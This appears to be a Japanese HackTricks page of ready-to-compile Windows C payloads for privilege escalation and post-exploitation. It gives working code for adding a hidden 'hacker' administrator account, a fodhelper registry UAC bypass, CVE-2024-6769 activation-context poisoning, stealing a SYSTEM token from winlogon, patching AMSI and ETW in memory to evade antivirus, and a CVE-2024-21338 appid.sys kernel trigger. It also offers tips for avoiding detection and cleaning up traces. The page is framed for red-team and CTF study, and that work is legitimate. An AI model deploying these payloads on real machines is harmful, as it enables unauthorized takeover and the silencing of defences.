# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C ペイロード

{{#include ../../banners/hacktricks-training.md}}

このページでは、Windows のローカル権限昇格や侵入後の活動で役立つ、**小さく自己完結した C のコードスニペット**を集めています。  各ペイロードは**コピー＆ペーストしやすい**ように設計されており、Windows API / C ランタイムだけで動作し、`i686-w64-mingw32-gcc`（x86）または `x86_64-w64-mingw32-gcc`（x64）でコンパイルできます。

> ⚠️  これらのペイロードは、プロセスがその操作に必要な最低限の権限をすでに持っていることを前提としています（例：`SeDebugPrivilege`、`SeImpersonatePrivilege`、または UAC バイパスに必要な中整合性レベルのコンテキスト）。  脆弱性の悪用によって任意のネイティブコードを実行できるようになった**レッドチーム演習や CTF の環境**での使用を想定しています。

---

## <span class="translation-source-anchor" id="ローカル-administrator-user-を追加する"></span><span class="translation-source-anchor" id="add-local-administrator-user"></span>ローカル管理者ユーザーを追加する

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijackmedium--high-integrity"></span><span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC バイパス – `fodhelper.exe` のレジストリハイジャック（中 → 高整合性）
信頼されたバイナリ **`fodhelper.exe`** が実行されると、以下のレジストリパスが **`DelegateExecute` verb をフィルタリングせずに** 照会されます。  攻撃者はそのキーにコマンドを設定することで、ファイルをディスクに書き込むこと *なく* UAC をバイパスできます。<sup>[[1]](#references)</sup>

*`fodhelper.exe` が照会するレジストリパス*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
昇格した権限で `cmd.exe` を起動する最小限の PoC:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Windows 10 22H2 と Windows 11 23H2（2025年7月のパッチ適用済み）でテスト済み。このバイパスは、Microsoft が `DelegateExecute` パスで欠落している整合性チェックを修正していないため、現在も機能する。*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC バイパス – アクティベーションコンテキストのキャッシュポイズニング（`ctfmon.exe`、CVE-2024-6769）
ドライブの再マッピングとアクティベーションコンテキストのキャッシュポイズニングは、パッチ適用済みの Windows 10/11 ビルドでも機能する。これは、`ctfmon.exe` が高い整合性レベルの信頼された UI プロセスとして動作し、呼び出し元が偽装した `C:` ドライブから読み込み、`CSRSS` がキャッシュした DLL のリダイレクトをそのまま再利用するためである。悪用の流れは次のとおり。`C:` を攻撃者が制御するストレージに向け直し、トロイの木馬化した `msctf.dll` を配置し、`ctfmon.exe` を起動して高い整合性レベルを獲得する。次に、`CSRSS` にマニフェストをキャッシュさせ、自動昇格するバイナリ（`fodhelper.exe` など）が使用する DLL をリダイレクトする。これにより、次回の起動時には UAC プロンプトなしでペイロードが読み込まれる。<sup>[[5]](#references)</sup>

実際の手順：
1. 偽の `%SystemRoot%\System32` ツリーを用意し、ハイジャックする予定の正規バイナリ（多くの場合は `ctfmon.exe`）をコピーする。
2. `DefineDosDevice(DDD_RAW_TARGET_PATH)` を使用して、自分のプロセス内で `C:` を再マッピングする。変更がローカルにとどまるよう、`DDD_NO_BROADCAST_SYSTEM` を指定する。
3. DLL とマニフェストを偽のツリーに配置し、`CreateActCtx/ActivateActCtx` を呼び出してマニフェストをアクティベーションコンテキストのキャッシュに登録する。その後、自動昇格するバイナリを起動し、リダイレクトされた DLL がシェルコードに直接解決されるようにする。
4. 作業が終わったら、キャッシュエントリを削除する（`sxstrace ClearCache`）か再起動して、攻撃者の痕跡を消す。

<details>
<summary>C - 偽ドライブとマニフェストのポイズニング用ヘルパー（CVE-2024-6769）</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

クリーンアップのヒント: テスト中に SYSTEM 権限を取得した後は、`sxstrace Trace -logfile %TEMP%\sxstrace.etl` を実行し、続けて `sxstrace Parse` を実行してください。ログに自分のマニフェスト名が表示されるなら、防御側にも見えるため、実行のたびにパスを変更してください。

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>トークンの複製によって SYSTEM シェルを起動する（`SeDebugPrivilege` + `SeImpersonatePrivilege`）
現在のプロセスが `SeDebug` と `SeImpersonate` の権限を **両方** 保有している場合（多くのサービスアカウントでは一般的です）、`winlogon.exe` からトークンを奪い、複製して、昇格したプロセスを起動できます:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
仕組みについてさらに詳しくは、以下を参照してください。

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="子プロセスをprotected-process-light-pplとして作成する"></span><span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>インメモリでの AMSI と ETW のパッチ（防御回避）
最新の AV/EDR エンジンの多くは、悪意のある動作を検査するために **AMSI** と **ETW** に依存しています。  現在のプロセス内で早期に両方のインターフェースへパッチを適用すると、スクリプトベースのペイロード（PowerShell や JScript など）がスキャンされなくなります。<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*上記のパッチは現在のプロセスにのみ適用されます。実行後に新しい PowerShell を起動すると、AMSI/ETW による検査なしで実行されます。*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>子プロセスを Protected Process Light (PPL) として作成する
`STARTUPINFOEX` と `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL` を使用し、子プロセスの作成時に PPL 保護レベルを要求します。これは文書化された API であり、対象のイメージが要求された署名者クラス（Windows/WindowsLight/Antimalware/LSA/WinTcb）に対応する署名を持つ場合にのみ成功します。<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

最も一般的に使用されるレベル:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Process Explorer/Process Hacker で Protection 列を確認し、結果を検証してください。

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>`appid.sys` Smart-Hash を介した Local Service -> Kernel（`IOCTL 0x22A018`、CVE-2024-21338）
`appid.sys` はデバイスオブジェクト（`\\.\\AppID`）を公開しており、その smart-hash メンテナンス用 IOCTL は、呼び出し元が `LOCAL SERVICE` として実行されている場合、ユーザーが指定した関数ポインタを受け入れます。Lazarus はこれを悪用して PPL を無効化し、任意のドライバーを読み込んでいるため、レッドチームはラボで使用できるトリガーをあらかじめ用意しておくべきです。<sup>[[6]](#references)</sup>

運用上の注意:
- 引き続き `LOCAL SERVICE` トークンが必要です。`SeImpersonatePrivilege` を使用して `Schedule` または `WdiServiceHost` からトークンを奪取し、ACL チェックを通過できるよう、デバイスにアクセスする前に偽装してください。
- IOCTL `0x22A018` は、2 つのコールバックポインタ（長さの照会用と読み取り関数用）を含む構造体を要求します。両方を、トークンの上書きを組み立てるか ring-0 プリミティブをマッピングするユーザーモードのスタブに向けてください。ただし、KernelPatchGuard によって処理の途中でクラッシュしないよう、バッファは RWX に保ってください。
- 成功したら偽装を解除し、デバイスハンドルを元に戻してください。防御側は現在、予期しない `Device\\AppID` ハンドルを探しているため、権限を取得したら直ちにそのハンドルを閉じてください。

<details>
<summary>C - `appid.sys` smart-hash の悪用に用いるトリガーの骨組み</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

武器化されたビルド向けの最小限の修正: `VirtualAlloc` で RWX セクションをマップし、トークン複製スタブをそこにコピーして、`KernelThunk = section` を設定します。`DeviceIoControl` が戻れば、PPL の下でも SYSTEM 権限になっているはずです。

---

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [最初の投稿: ようこそ、そしてファイルレス UAC バイパス (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [メモリパッチによる AMSI バイパス](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – 最小構成の PPL プロセスランチャー](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute 関数 (Win32 アプリ) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [新たなエクスプロイトチェーンによって可能になった Windows UAC バイパス](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus と FudModule ルートキット: 管理者権限からカーネル権限へのゼロデイ攻撃による BYOVD の先へ](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
